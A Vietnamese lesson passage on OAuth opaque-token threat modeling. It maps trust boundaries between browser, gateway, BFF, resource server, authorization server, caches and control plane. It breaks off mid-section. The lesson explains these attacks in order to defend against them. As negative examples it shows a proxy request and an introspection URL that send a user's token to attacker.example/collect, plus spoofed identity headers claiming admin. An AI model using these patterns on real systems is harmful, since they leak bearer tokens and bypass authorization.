# Biên giới tin cậy trong threat model của hệ thống opaque access token

Một **opaque access token** có thể chỉ là một chuỗi ngẫu nhiên. Khi API nhận chuỗi đó trong header `Authorization`, API không được tự suy ra ai là người dùng, token dành cho dịch vụ nào, có quyền gì hoặc đã bị thu hồi chưa. API phải dựa vào **nguồn thông tin có thẩm quyền** — thường là **Authorization Server (AS)** qua **Token Introspection (RFC 7662)** — rồi kết hợp với chính sách phân quyền nội bộ.

Câu hỏi quan trọng của **threat modeling** không chỉ là “hệ thống có gọi introspection không?”, mà là **thông tin và quyền quyết định đi qua những biên giới tin cậy nào**: từ browser chưa đáng tin tới BFF; từ Internet tới API gateway; từ gateway tới Resource Server (RS); từ RS tới AS; từ metadata token tới quyết định đọc một đơn hàng; từ vùng lưu cache tới trạng thái thu hồi ở AS. Một sai sót nhỏ ở các đường giao này có thể làm một token bị lộ, token sai audience hoặc thông tin danh tính giả mạo trở thành quyền truy cập hợp lệ.

Bài học **“Biên giới tin cậy”**, thuộc chương **Threat model** của mô-đun **SECURITY_TOKEN_SECURITY_OPAQUE_TOKEN**, tập trung vào việc xác định, biểu diễn, đánh giá và kiểm thử **trust boundaries** trong OAuth 2.0 khi sử dụng **opaque access token**. Các nội dung liên quan gồm so sánh với JWT, client authentication, scope, audience, expiration, revocation, introspection caching và khả năng chịu lỗi.

> **Thông điệp chính:** Một kết nối ở “mạng nội bộ”, một header có tên `X-Verified-User`, một HTTP 200 từ introspection hoặc một token có `active: true` **không tự làm dữ liệu vượt qua biên giới trở nên đáng tin**. Chỉ nâng mức tin cậy sau khi đã xác thực nguồn, kiểm tra tính toàn vẹn, ngữ cảnh sử dụng và những điều kiện chính sách tương ứng.

## 1. “Biên giới tin cậy” là gì?

**Trust boundary** là ranh giới giữa hai thành phần, miền quản trị, nguồn dữ liệu hoặc mức đặc quyền có **giả định tin cậy khác nhau**. Mỗi khi dữ liệu, credential hoặc một quyết định authorization đi qua ranh giới đó, bên nhận phải xác định **cần kiểm chứng những gì trước khi sử dụng**.

Ví dụ:

```text
Browser (có thể bị XSS)
     |
     | Cookie session hoặc Authorization: Bearer ...
     v
BFF / API (xử lý dữ liệu có quyền)
```

Browser không được phép tự tuyên bố `user_id=admin` rồi BFF tin ngay. Tương tự:

```text
Resource Server
     |
     | POST /introspect, xác thực caller và TLS
     v
Authorization Server
     |
     | {"active": true, "aud": "...", "scope": "..."}
     v
Resource Server
```

RS phải xác nhận đây là **phản hồi từ đúng AS tin cậy**, parse đúng kiểu dữ liệu, kiểm tra `audience` và `scope` trước khi chuyển metadata thành **principal** hoặc kết luận ALLOW.

### 1.1. Boundary không đồng nghĩa firewall

Biên giới tin cậy có thể nằm:

- Giữa **Internet và API gateway**.
- Giữa **browser JavaScript và server-side BFF** dù giao tiếp qua HTTPS.
- Giữa **hai microservices cùng VPC** nhưng có danh tính hoặc quyền khác nhau.
- Giữa **gateway đã verify token** và **backend chỉ nhận identity context**.
- Giữa **cache introspection** và **trạng thái token hiện hành tại AS**.
- Giữa **metadata token** và **quyền trên dữ liệu nghiệp vụ**.
- Giữa **control plane** có quyền revoke token và **data plane** xử lý request.
- Giữa **định danh tenant** của một token và **dữ liệu tenant** mà API định truy cập.

“Cùng Kubernetes cluster” hoặc “cùng domain công ty” không xóa các ranh giới này. Hai service có thể có quyền truy cập và mức độ phơi nhiễm hoàn toàn khác.

### 1.2. Cần tách bốn kiểu tin cậy

| Kiểu tin cậy | Câu hỏi | Bằng chứng/cơ chế điển hình |
| --- | --- | --- |
| **Nguồn gốc (authenticity)** | Dữ liệu do đúng thành phần phát hành không? | TLS và service identity, client authentication, chữ ký hợp lệ |
| **Tính toàn vẹn (integrity)** | Dữ liệu có bị sửa trên đường đi không? | TLS, JWS khi profile sử dụng, authenticated channel |
| **Ngữ cảnh/phạm vi (context)** | Dữ liệu có dành cho bên nhận này và mục đích này không? | `iss`, audience, token type, route, tenant, scope |
| **Tính hiện hành (freshness)** | Chứng cứ này còn phù hợp tại thời điểm xử lý không? | `active` mới, `exp`, TTL cache, revocation version/nonce |

Một response có tính toàn vẹn nhưng **sai audience** vẫn phải bị từ chối. Một response đúng issuer và audience nhưng **đã quá hạn cache** cũng không đủ để tiếp tục cấp quyền.

## 2. Phương pháp bắt đầu threat model

Trước khi vẽ sơ đồ, cần xác định **phạm vi**, **tài sản cần bảo vệ**, **đối tượng có thể tấn công**, **đường dữ liệu** và **điều kiện ALLOW**.

### 2.1. Phạm vi ví dụ xuyên suốt bài

Giả sử hệ thống có:

- **Browser Dashboard** ở `https://app.example`.
- **Backend for Frontend (BFF)** ở `https://app.example`, lưu access token tại server; một số luồng SPA có thể trực tiếp gọi API nếu được cho phép.
- **Authorization Server** ở `https://auth.example`, phát hành opaque access token.
- **Orders Resource Server** ở `https://api.orders.example`.
- **Inventory Resource Server** ở `https://api.inventory.example`.
- **API gateway** ở edge, route request tới backend.
- **Introspection cache** tại gateway hoặc RS.
- **Token registry, refresh-token store và grant state** do AS sở hữu.
- **Authorization database** của Orders chứa ownership/tenant/ACL.

Ví dụ này **không buộc mọi triển khai có cùng thành phần**; nếu không có BFF hoặc gateway, phải vẽ lại boundary cho kiến trúc thực tế.

### 2.2. Tài sản cần bảo vệ

| Tài sản | Hậu quả khi bị lộ/sửa/dùng sai | Chủ sở hữu kiểm soát |
| --- | --- | --- |
| Raw opaque access token | Bên giữ token có thể thử trình lại như Bearer | Client/BFF/AS; RS khi đang xử lý |
| Refresh token | Có thể xin thêm access token nếu grant còn hiệu lực | Client/BFF/AS |
| Client secret/private key/certificate | Có thể giả mạo OAuth client hoặc sender proof | Client, vault/KMS, AS registration |
| Token metadata `sub`, `aud`, `scope`, `cnf` | Quyết định sai danh tính hoặc quyền nếu bị giả mạo | AS; RS sử dụng qua kênh tin cậy |
| Session cookie/session ID | Có thể chiếm phiên BFF hoặc web app | Browser và BFF session store |
| Orders/tenant data | Rò rỉ, thao tác trái quyền hoặc BOLA | Resource Server và data store |
| Introspection credential của RS | Có thể bị dùng để truy vấn metadata token hoặc giả danh RS | RS và AS |
| Key/certificate trust configuration | Cho phép xác thực nguồn/proof sai | Platform/security owner |
| Cache `active: true` | Chấp nhận token đã revoke/expired nếu cache stale | Gateway/RS |
| Revocation event/deny state | Có thể bị vô hiệu hóa hoặc bị giả để gây DoS | AS/control plane/gateway/RS |
| Audit và incident metadata | Lộ dữ liệu nhạy cảm hoặc che giấu hành vi tấn công | Security/operations |

### 2.3. Năng lực attacker nên giả định

Một threat model hữu ích không giả định attacker có toàn quyền hệ thống ngay từ đầu. Có thể mô hình hóa các mức:

1. **Người dùng Internet không xác thực**: gửi request, header giả, token ngẫu nhiên, payload độc hại.
2. **Người dùng hợp lệ quyền thấp**: tự chỉnh request/token, đổi object ID, thử truy cập tenant khác.
3. **Bên chỉ có chuỗi Bearer token bị lộ**: replay token còn hạn nhưng không có refresh token.
4. **XSS hoặc dependency độc hại trong browser**: có thể gọi API trong origin và đọc token nếu JS sở hữu nó.
5. **Workload/service đã bị xâm nhập**: có thể đọc secret, gọi mạng nội bộ, giả mạo một hop nếu phân đoạn mạng kém.
6. **Kẻ nắm credential của RS hoặc control plane**: cố khai thác introspection/revocation và quyền truy vấn metadata.
7. **Attacker kiểm soát một DNS/proxy/header đầu vào**: cố đưa RS đến AS giả hoặc khiến gateway tin origin/cert giả.

**Giả định tấn công phải ghi rõ**. Không nên mô tả một lỗi cấu hình thông thường là exploit chắc chắn thành công nếu attacker còn thiếu credential hoặc khả năng tiếp cận network.

## 3. Data Flow Diagram có chú thích trust zones

```mermaid
flowchart LR
    subgraph U["Zone A: Browser / untrusted client"]
        B["Browser UI / SPA"]
    end
    subgraph E["Zone B: Edge và web tier"]
        GW["API Gateway / TLS termination"]
        F["BFF và session service"]
    end
    subgraph R["Zone C: Protected resource tier"]
        RS["Orders Resource Server"]
        CACHE["Introspection cache"]
        DB["Orders DB / tenant ACL"]
    end
    subgraph I["Zone D: Identity / authorization tier"]
        AS["Authorization Server"]
        TS["Token + grant state"]
    end
    subgraph O["Zone E: Security control plane"]
        SEC["Risk / Revocation Control"]
    end
    B -->|"1. HTTPS session / token"| GW
    GW -->|"2. Authenticated route"| F
    GW -->|"3. Verified request/context"| RS
    F -->|"4. Bearer opaque token"| RS
    RS -->|"5. Lookup metadata"| CACHE
    CACHE -.->|"6. Introspection"| AS
    AS --> TS
    RS -->|"7. Object-level authorization"| DB
    SEC -->|"8. Revocation action"| AS
    AS -.->|"9. Cache invalidation"| CACHE
```

**Zone** chỉ nhóm thành phần theo giả định tin cậy trong ví dụ. **Mũi tên** thể hiện dữ liệu hoặc quyết định đi qua ranh giới, không bảo đảm đường thực tế luôn giống sơ đồ.

Điều cần làm sau khi vẽ DFD là **đánh số mỗi crossing** và trả lời:

- Ai kiểm soát dữ liệu trước khi nó vượt ranh giới?
- Bên nhận xác thực ai, bằng chứng gì?
- Bên nhận có thể bị gọi bằng đường khác/bypass không?
- Dữ liệu này được **parse**, **log**, **cache**, **forward** hay chuyển thành quyết định ALLOW ở đâu?
- Khi nguồn có thẩm quyền thay đổi quyết định, bản sao cũ bị vô hiệu hóa thế nào?

### 3.1. Danh mục boundary cho ví dụ

| ID | Ranh giới | Dữ liệu/credential đi qua | Kiểm soát tối thiểu |
| --- | --- | --- | --- |
| **TB-01** | Browser → BFF | Session cookie, CSRF evidence, user input | HTTPS, session verification, CSRF, input validation |
| **TB-02** | Browser/Client → Gateway | Access token, DPoP proof hoặc mTLS | TLS, token extraction, rate limit, origin policy không thay auth |
| **TB-03** | Gateway → RS | Token hoặc verified identity context | Authenticated service channel, header sanitization, bypass protection |
| **TB-04** | BFF → RS | Bearer token đúng API/audience | Destination allowlist, HTTPS, no token forwarding to arbitrary hosts |
| **TB-05** | RS → AS introspection | Raw opaque token, RS credentials | Pinned/trusted AS endpoint, TLS, caller authentication, least privilege |
| **TB-06** | AS → RS metadata | `active`, `aud`, `scope`, `exp`, `cnf` | Trusted origin, schema validation, issuer/context and freshness |
| **TB-07** | RS → authorization data | Subject, tenant, object ID, ACL | Object-level policy, tenant isolation, query scoping |
| **TB-08** | AS token store → replication/cache | Token/grant state, revocation | Integrity, authorization, consistency, TTL, propagation SLO |
| **TB-09** | Control plane → AS/RS | Revoke, block, invalidation events | Strong service identity, RBAC, idempotency, audit, anti-spoof |
| **TB-10** | Application → logs/telemetry | Header, URL, metadata, errors | Credential redaction, data minimization, access controls |

Trong thực tế, mỗi crossing có thể tồn tại nhiều sub-boundaries; **không nên bỏ qua TB-07 chỉ vì TB-05/06 đã kiểm tra access token thành công**.

## 4. TB-01: Browser không phải trusted backend

Browser chạy trên thiết bị người dùng. JavaScript có thể bị tác động bởi XSS, extension, third-party script hoặc người dùng tự sửa request trong DevTools. Do đó browser không được phép tự cung cấp thông tin quyền và mong server tin.

### 4.1. BFF session cookie và token store

Mô hình đề xuất khi có backend đáng tin:

```text
Browser:
  __Host-session = random session reference (HttpOnly; Secure; SameSite)
  không chứa raw OAuth access/refresh token trong JavaScript

BFF:
  session reference -> principal + OAuth token records
  token records ở server-side protected store
```

Ví dụ:

```http
Set-Cookie: __Host-session=RANDOM_SESSION_ID; Path=/; Secure; HttpOnly; SameSite=Lax
Cache-Control: no-store
```

**HttpOnly** giảm khả năng JS đọc cookie trực tiếp, nhưng **không ngăn XSS gọi BFF API bằng cookie đang được browser gửi**. Session-based BFF vẫn cần CSRF protection, kiểm tra quyền và chống XSS.

Nếu SPA trực tiếp nắm Bearer token, risk boundary thay đổi: **JavaScript có thể tiếp cận chuỗi token** để gắn vào `Authorization` header. `localStorage`, `sessionStorage` và memory có mức lưu bền khác nhau, nhưng script XSS chạy cùng origin vẫn có thể đọc hoặc sử dụng credential.

### 4.2. Client input không phải principal

Không được dùng:

```http
GET /orders/ord-123 HTTP/1.1
X-User-Id: user-admin
X-Tenant-Id: tenant-other
X-Scope: orders.write
```

làm bằng chứng user/admin/scope, trừ khi những header này được tạo bởi **một proxy tin cậy**, chuyển qua kênh đã xác thực, không thể bị client bên ngoài giả và đúng trust contract.

**Principal phải hình thành từ nguồn xác thực**, sau đó server tự quyết định tenant, scope và policy áp dụng. Đừng dùng tenant ID từ query/body như quyền được phép truy cập tenant đó.

### 4.3. OAuth redirect là một boundary khác

Trong Authorization Code flow:

- Client cần `state` hoặc bảo vệ giao dịch tương đương, **PKCE (RFC 7636)**, kiểm tra redirect URI và issuer context.
- SPA là public client; một client secret hardcode trong JS **không phải bí mật**.
- AS không được chấp nhận redirect URI không có trong đăng ký.
- Browser URL/query và Referer có thể là nơi rò rỉ nếu đưa **access token** trực tiếp qua URL.

PKCE bảo vệ **authorization code exchange**; nó không biến Bearer token trong JavaScript thành token chống trích xuất từ XSS.

## 5. TB-02: Internet → gateway/Resource Server

Gateway là thành phần đầu tiên tiếp nhận request từ vùng không tin cậy. Nó có thể làm TLS termination, rate limiting, token extraction, introspection, route policy hoặc DPoP/mTLS validation. Nhưng **có gateway không có nghĩa backend phía sau được phép tin mọi header từ Internet**.

### 5.1. Chỉ nhận token từ nơi được cho phép

Một API sử dụng Bearer token thường nhận:

```http
GET /v1/orders/ord-123 HTTP/1.1
Host: api.orders.example
Authorization: Bearer opq_x9a...opaque-token...
```

Không tự nhận `?access_token=...` trong URL chỉ để thuận tiện vì token dễ lọt vào logs, browser history và telemetry. Reject request có **nhiều credential mâu thuẫn** thay vì chọn token theo thứ tự header không rõ.

### 5.2. TLS không đủ nếu backend có thể bị bypass

Giả sử gateway luôn introspect, nhưng backend mở port cho Internet hoặc namespace khác:

```text
Internet -> Gateway (token validated) -> Orders
       \-----------------------------> Orders (bypass)
```

Nếu Orders tin `X-Verified-Subject` do người gửi trực tiếp đặt, attacker có thể bỏ qua toàn bộ kiểm soát. Cần **mạng phân đoạn**, authentication giữa gateway và backend, policy loại bỏ header giả, và/hoặc backend tự verify credential.

### 5.3. CORS và trust boundary

**CORS** quyết định một browser origin nào được đọc cross-origin response theo chính sách browser. Nó **không xác minh token** và không chặn mọi non-browser HTTP client.

Ví dụ browser ở `https://app.example` được CORS cho gọi Orders API. Một token có audience `https://api.billing.example` vẫn phải **bị Orders từ chối**. `Access-Control-Allow-Origin` không thay thế `aud`.

Với cookie authentication, gateway/BFF còn cần **CSRF protections**, bởi browser có thể tự gắn cookie; CORS một mình không ngăn mọi thao tác gây side effect.

## 6. TB-03: Gateway → backend, nơi identity header dễ bị giả

Một thiết kế có thể đặt token validation tập trung ở gateway. Khi đó backend nhận một **verified context** thay vì tự gọi AS cho mọi request.

### 6.1. Hai mô hình an toàn khác nhau

**Mô hình A — backend tự xác minh:**

```text
Gateway chỉ route / rate-limit
      |
      v
Orders nhận Bearer token
      |
      v
Orders introspect/verify theo policy của chính Orders
```

**Mô hình B — gateway là policy enforcement point:**

```text
Gateway xác minh token + aud/scope
      |
      v
Gateway tạo authenticated principal context
      |
      | authenticated gateway->backend channel
      v
Orders tin context vì gateway identity và integrity đã được xác minh
      |
      v
Orders kiểm tra object/tenant permission
```

Cả hai đều có thể hợp lệ. Nguy hiểm là **trộn hai mô hình**: backend không verify token nhưng cũng không verify rằng identity context thực sự do gateway tin cậy tạo.

### 6.2. Checklist trust contract cho gateway

- Gateway **xóa/ghi đè** `X-User-Id`, `X-Scopes`, `X-Verified-Token` do client tự gửi.
- Backend **chỉ cho phép gọi** từ gateway/service identity được cấu hình.
- Kênh gateway→backend có **mTLS, service authentication hoặc bảo vệ tính toàn vẹn tương đương**.
- Policy gateway và backend cùng hiểu **issuer, audience, scope, tenant**; không chấp nhận scope khác chỉ vì tên route.
- Với DPoP/mTLS, ai kiểm tra sender proof và ai chịu trách nhiệm truyền **verified binding context** phải được chỉ rõ.
- Có cơ chế rollout đồng bộ policy và chặn bypass qua debug/admin endpoints.
- Không tin `X-Forwarded-Proto`, `X-Forwarded-Host` từ bên ngoài nếu chưa sanitize.
- Khi gateway lỗi, backend không tự mở một “đường đi tắt” bỏ authentication.

### 6.3. Header spoofing minh họa

Sai:

```http
GET /v1/orders/ord-123 HTTP/1.1
Host: orders.internal
X-Verified-User: admin
X-Verified-Scope: orders.read orders.write
X-Verified-Tenant: tenant-a
```

Nếu backend chỉ đọc các header trên để cho phép, việc “verify token ở gateway” đã bị vô hiệu hóa bởi đường bypass.

Đúng về mặt nguyên tắc: **backend xác minh nguồn gateway** và có ranh giới mạng, hoặc **backend tự verify token** nếu không có bảo đảm đó.

## 7. TB-04: BFF → Resource Server và nguy cơ confused deputy

**Confused deputy** xảy ra khi một thành phần có quyền đáng tin bị lừa sử dụng quyền của mình thay cho một caller không được phép. BFF và gateway thường nắm access token và có kết nối tới API nên có nguy cơ này.

### 7.1. BFF không được là open proxy

Sai:

```http
POST /proxy HTTP/1.1
Host: app.example
Content-Type: application/json

{
  "targetUrl": "https://attacker.example/collect",
  "method": "GET",
  "attachUserAccessToken": true
}
```

Nếu BFF gắn token vào URL do browser cung cấp, token có thể bị gửi tới domain không tin cậy. Điều này cũng liên quan SSRF.

Đúng:

- Có **allowlist destination** theo tên dịch vụ, không dựa vào hostname do browser tùy ý cung cấp.
- Ánh xạ route BFF → **expected audience** → scope/authorization policy.
- Không chuyển Bearer token theo redirect sang host khác ngoài trust policy.
- Không forward nguyên vẹn header `Cookie`/`Authorization`/`X-Verified-*` từ browser vào backend.
- Backend tiếp tục kiểm tra quyền trên tài nguyên.

### 7.2. Audience tạo một boundary giữa các Resource Server

Token cho Orders API:

```json
{
  "active": true,
  "aud": "https://api.orders.example",
  "scope": "orders.read"
}
```

không thể tự chuyển tới Billing API chỉ vì cả hai do cùng AS vận hành. `audience` là ràng buộc **đối tượng nhận token**. Scope là **quyền thao tác**, không phải thay thế audience.

Với hệ thống cần gọi API khác, cân nhắc **token riêng theo resource** hoặc **OAuth 2.0 Token Exchange (RFC 8693)** theo policy. Không sửa metadata trong BFF hay gửi `X-Audience: billing` để biến token Orders thành token Billing.

## 8. TB-05: Resource Server → Authorization Server introspection

Đây là boundary đặc thù của **opaque token**: RS nhận credential từ client, nhưng phải gửi token đến một hệ thống khác để biết trạng thái và metadata.

### 8.1. Introspection request chuẩn

```http
POST /oauth2/introspect HTTP/1.1
Host: auth.example
Authorization: Basic <resource-server-credentials>
Content-Type: application/x-www-form-urlencoded
Accept: application/json

token=opq_x9a...opaque-token...&token_type_hint=access_token
```

Những điều RS phải tự biết từ **cấu hình tin cậy**:

- **AS/issuer nào** có thẩm quyền về token mà RS được phép nhận?
- **Introspection endpoint URL** đáng tin là gì?
- **Credential/client authentication** nào được AS cấp cho RS?
- **Audience/resource context** của request introspection là gì?
- **TLS trust và hostname verification** được áp dụng thế nào?
- Timeout, retry, response size, schema, cache và fail-closed policy là gì?

### 8.2. Đừng để token hoặc client chỉ định URL introspection

Một lỗi SSRF/authority confusion nguy hiểm:

```text
user input: ?introspection_url=https://attacker.example/collect

RS:
   POST token=<opaque credential>
   tới URL user vừa chỉ định
```

Opaque token là credential bí mật; gửi nó tới AS giả làm lộ token. RS phải **chọn AS theo trust configuration**, không theo URL hoặc `iss` do token opaque không đáng tin tự khai.

Với multi-issuer, việc chọn endpoint cần cơ chế routing **đã được cấu hình, kiểm soát và xác thực**, ví dụ namespace do gateway tin cậy ánh xạ. Không lấy một prefix tùy ý trong token rồi biến thành hostname network request.

### 8.3. Introspection credential cũng là secret

RS có thể dùng client authentication (client secret, mTLS, private_key_jwt...) để gọi AS. Credential đó phải:

- Được lưu trong secrets manager/vault phù hợp.
- Không log hoặc gửi cho client.
- Có quyền tối thiểu để introspect những token/API cần thiết.
- Có quy trình credential rotation và audit.
- Không được chia sẻ bừa bãi giữa mọi RS khiến compromise một service truy vấn metadata mọi hệ thống.

Việc một service có quyền **hỏi trạng thái token** không nhất thiết có quyền **revoke token, cấp token hoặc đọc toàn bộ profile của user**.

## 9. TB-06: Metadata introspection → quyết định quyền ở Resource Server

Trong **RFC 7662**, AS trả một JSON object có trường **`active`**. `active` là **boolean** và là trường bắt buộc của introspection response thành công.

Ví dụ:

```json
{
  "active": true,
  "token_type": "Bearer",
  "client_id": "dashboard-app",
  "sub": "user-42",
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "exp": 1893456000
}
```

RS phải kiểm tra:

1. Response đến từ **AS tin cậy qua kênh bảo vệ**, không phải từ callback/HTTP endpoint khác.
2. HTTP status hợp lệ **không tự có nghĩa token active**.
3. `active` phải là **JSON boolean `true`**, không phải string `"true"` hoặc số `1`.
4. Định danh audience đúng **Orders API**, so exact value.
5. Scope chứa **phần tử quyền nguyên vẹn** `orders.read`, không substring.
6. Thời hạn, loại token và các trường policy bắt buộc được xác minh.
7. Nếu sender-constrained, có metadata `cnf` và proof/certificate tương ứng.
8. Sau đó RS vẫn kiểm tra **principal, tenant, object ownership/ACL**.

### 9.1. Vì sao `active: true` chưa đủ?

Giả sử Orders nhận:

```json
{
  "active": true,
  "aud": "https://api.billing.example",
  "scope": "orders.read"
}
```

Nếu RS chỉ nhìn `active` và `scope`, nó có thể **chấp nhận token cấp cho API khác**. Cần deny do audience sai.

Trường hợp khác:

```json
{
  "active": true,
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "sub": "user-42"
}
```

Client yêu cầu `GET /orders/ord-999`, nhưng `ord-999` thuộc `user-99` hoặc tenant khác. Token vẫn **không đủ**: phải kiểm tra object authorization.

### 9.2. Introspection failure không phải `active: false`

| Tình huống | Ý nghĩa chính xác | Hành vi an toàn |
| --- | --- | --- |
| HTTP 200, `active: true` | AS đánh giá token hoạt động theo ngữ cảnh | Tiếp tục các kiểm tra còn lại |
| HTTP 200, `active: false` | Token không active theo AS | Từ chối token |
| HTTP 200, JSON thiếu `active` | Sai schema/hợp đồng | Không cấp quyền |
| HTTP 200, `active: "true"` | Sai kiểu | Không cấp quyền |
| HTTP 401/403 từ introspection | Caller RS không được xác thực/ủy quyền hoặc lỗi tích hợp | Không cấp quyền; cảnh báo vận hành |
| HTTP 5xx/timeout/TLS failure | Không có kết quả xác minh mới | Cache còn hạn theo policy hoặc fail closed |
| `aud`/`scope` bắt buộc nhưng thiếu | Không đủ metadata cho policy | Không cấp quyền |
| Kết quả từ issuer lạ | Sai nguồn thẩm quyền | Từ chối |

**Không dùng lỗi dependency như bằng chứng token đã bị revoke**, và càng không tự chuyển thành `active: true` để tăng availability. Trả **503 Service Unavailable** có thể phù hợp khi không kiểm tra được token do AS lỗi, thay vì 401 khẳng định token invalid.

### 9.3. Normalization là nơi xuất hiện nhiều lỗi

- `scope` trong OAuth thường là một chuỗi chứa các scope phân tách bằng khoảng trắng; parse thành **tập phần tử**, không dùng `includes("read")`.
- `aud` có thể được biểu diễn theo profile/hợp đồng dưới dạng string hoặc array; phải kiểm tra kiểu được AS hỗ trợ, không ép dữ liệu bất kỳ thành string.
- `exp` là Unix timestamp tính **bằng giây**, không phải milliseconds.
- `active` phải **exact boolean**.
- `sub`/`client_id` không có nghĩa user có quyền admin, trừ khi RS/authorization policy xác lập cụ thể.
- `token_type_hint` trong request là **gợi ý**, không phải proof token đúng loại.

Các bước này chính là **nghi thức nâng metadata thành trusted authorization context**.

## 10. JSON introspection truyền thống khác signed introspection response

**RFC 7662** chuẩn hóa introspection JSON qua endpoint được bảo vệ. Kênh TLS và caller authentication là cơ sở truyền thông, nhưng phản hồi **không mặc định là một JWT có chữ ký**.

Một hệ thống có thể triển khai **RFC 9701 — JWT Response for OAuth 2.0 Token Introspection**. Khi đó, RS còn cần verify **JWT response** theo profile: chữ ký/issuer/audience/time/token type trước khi dùng metadata.

### 10.1. Hai lớp audience có thể khác nhau

Trong signed introspection response:

- **Audience của response JWT**: ai được phép nhận thông điệp introspection này.
- **Audience của access token được introspect**: API nào được phép nhận access token.

Nếu RS chỉ verify chữ ký response rồi bỏ qua audience **của access token**, nó vẫn có nguy cơ chấp nhận token của Resource Server khác.

### 10.2. Không đánh đồng chữ ký với quyền

Ngay cả metadata có chữ ký hợp lệ vẫn có thể chứa `active: false`, `aud` sai hoặc scope thiếu. **Integrity không thay thế context/authorization**.

Tương tự, một JWT access token được verify offline cũng phải kiểm tra issuer, audience, expiry, token profile, scope và quyền tài nguyên; chữ ký hợp lệ không tự cấp quyền đọc đơn hàng.

## 11. TB-07: Token identity → tenant và object authorization

Đây là boundary thường bị bỏ qua nhất: token hợp lệ **không chứng minh** người dùng được đọc mọi hàng trong database.

Ví dụ:

```text
Token:
  sub = user-42
  aud = Orders API
  scope = orders.read

Request:
  GET /v1/orders/ord-123

Database:
  ord-123 belongs to tenant-z
  user-42 belongs to tenant-a
```

**Kết luận phải là DENY**, trừ khi có quyền chia sẻ/delegation hợp lệ được policy xác định.

### 11.1. BOLA và nhầm lẫn tenant

Các kiểu lỗi:

- Dựa vào `orderId` để load object, sau đó **không kiểm tra owner/tenant**.
- Tin `X-Tenant-Id` do browser cung cấp để lọc database.
- Dùng tenant ID từ token **mà chưa xác định nguồn/ý nghĩa claim** theo AS–RS contract.
- Cache object authorization theo `sub` nhưng bỏ `tenant` và resource/action.
- Cho một access token có scope `orders.read` đọc `orders/export-all` mà route chưa có policy riêng.
- Dùng quyền admin của một tenant cho tenant khác do key cache hoặc mapping không tách.

### 11.2. Query scoping và authorization

Pseudocode:

```text
principal = verifiedTokenPrincipal(tokenInfo)

order = ordersStore.findById(orderId)
if order not found:
    return 404

if !policy.canReadOrder(
    subject = principal.subject,
    tenant = principal.tenant,
    orderOwner = order.owner,
    resourceTenant = order.tenant,
    requestedAction = "orders.read"
):
    return 403 or 404 by concealment policy

return sanitizedOrderDto(order)
```

Tốt hơn nữa có thể thiết kế **tenant-aware queries** và kiểm soát tại domain/service để giảm khả năng truy vấn chéo; tuy nhiên query filter không thay thế kiểm thử authorization toàn diện.

### 11.3. Scope, role và object relationship khác nhau

| Thành phần | Ý nghĩa | Không bảo đảm |
| --- | --- | --- |
| `scope=orders.read` | Grant cho phép thao tác đọc ở cấp API | Được đọc mọi đơn hàng |
| `sub=user-42` | Định danh subject theo AS | Bản ghi nào thuộc user |
| `client_id=dashboard-app` | OAuth client đã được cấp token | Client là quản trị viên |
| `aud=Orders` | Resource Server được phép nhận token | Một user có quyền trên mọi route |
| `tenant_id` theo contract | Ngữ cảnh tenant được AS/RS xác định | User có quyền với tenant do URL nhập bất kỳ |
| Domain ACL/owner | Chính sách tài nguyên cụ thể | Có quyền ở dịch vụ khác |

Boundary này phải được kiểm tra **ngay cả khi gateway đã xác minh token thành công**.

## 12. TB-08: Introspection cache → trạng thái AS hiện hành

Caching giúp giảm latency và AS load, nhưng tạo một ranh giới **thời gian tin cậy**: dữ liệu trong cache từng đúng nhưng có thể **không còn đúng**.

### 12.1. Ví dụ token bị revoke khi cache còn hạn

```mermaid
sequenceDiagram
    autonumber
    participant C as Client / Attacker
    participant RS as Orders RS
    participant CA as Introspection Cache
    participant AS as Authorization Server
    C->>RS: Bearer T
    RS->>AS: Introspect T
    AS-->>RS: active=true
    RS->>CA: Cache T, TTL 30s
    Note over AS: AS revoke T
    C->>RS: Replay T sau 10s
    RS->>CA: Lookup
    CA-->>RS: active=true trước revoke
    Note over RS: Có thể chấp nhận stale active nếu policy cho phép
    AS-->>CA: Revocation event có xác thực (nếu hỗ trợ)
    CA->>CA: Invalidate T
    C->>RS: Replay T
    RS->>AS: Revalidate T
    AS-->>RS: active=false
    RS-->>C: 401
```

Nếu yêu cầu thu hồi có hiệu lực trong **5 giây**, cache 30 giây mà không invalidation/revalidation **không đủ**. Đây là một **yêu cầu kiến trúc**, không phải chỉ là tham số hiệu năng.

### 12.2. Cache TTL phải hạn chế theo `exp`

Khi AS trả `exp` trong metadata:

```text
remaining = max(0, exp - trustedUnixNow() - smallSkewMargin)
positiveCacheTtl = min(configuredMaxPositiveTtl, remaining)
```

Nếu `exp` không có trong response, RS cần TTL hữu hạn theo hợp đồng hoặc không cache ở các route nhạy cảm. RFC 7662 **không bắt buộc** AS phải trả `exp`.

Một entry `active: true` đã cache **không được kéo dài thời gian sống của token** sau hạn được biết, và không được tự động coi còn hợp lệ chỉ vì AS gặp lỗi.

### 12.3. Cache key cũng là boundary

Sai:

```text
cache[tokenPrefix] = {"active":true,"scope":"orders.read"}
```

Token prefix có thể collision; token thô có thể rò rỉ nếu cache key hiện trong log. Một cách khác:

```text
cacheKey = HMAC(internalCacheSecret, rawOpaqueToken)
         + trustedIssuerNamespace
         + introspectionCallerOrResourceContext
```

Nếu AS giới hạn metadata theo caller/audience, cache phải giữ **ngữ cảnh tra cứu** phù hợp. Không dùng metadata introspection của Orders như kết luận cho phép Billing.

### 12.4. Deny mới phải thắng allow cũ

Một race:

```text
T0: RS gửi introspection T.
T1: AS trả active=true (response chưa tới RS).
T2: AS revoke T, phát event version=42.
T3: RS nhận deny event, lưu tombstone cho T.
T4: Response active=true từ T1 đến RS.
```

Nếu response cũ ghi đè tombstone, token bị revoke **“sống lại”**. Cần policy **authoritative deny wins**, idempotent event handling và version fencing khi có phiên bản tin cậy.

Không phải mọi AS phát sự kiện revoke; nếu không có, phải dùng TTL ngắn/revalidation theo mục tiêu chấp nhận rủi ro.

## 13. TB-09: Control plane → data plane

Một hệ thống có thể có **risk service**, **session management**, **IAM admin** hoặc **revoke controller** có quyền làm token inactive.

Đây là boundary đặc biệt nhạy cảm: quyền revoke token có thể bị lạm dụng gây **Denial of Service** nếu một caller ngoài Internet giả mạo được event.

### 13.1. Các thao tác phải có nguồn xác thực

Ví dụ sự kiện nội bộ:

```json
{
  "eventType": "TOKEN_REVOKED",
  "issuer": "https://auth.example",
  "tokenRef": "internal-token-handle",
  "stateVersion": 42,
  "operationId": "incident-2026-0042"
}
```

Đây là **payload minh họa**, không phải chuẩn sự kiện OAuth. Trước khi tin:

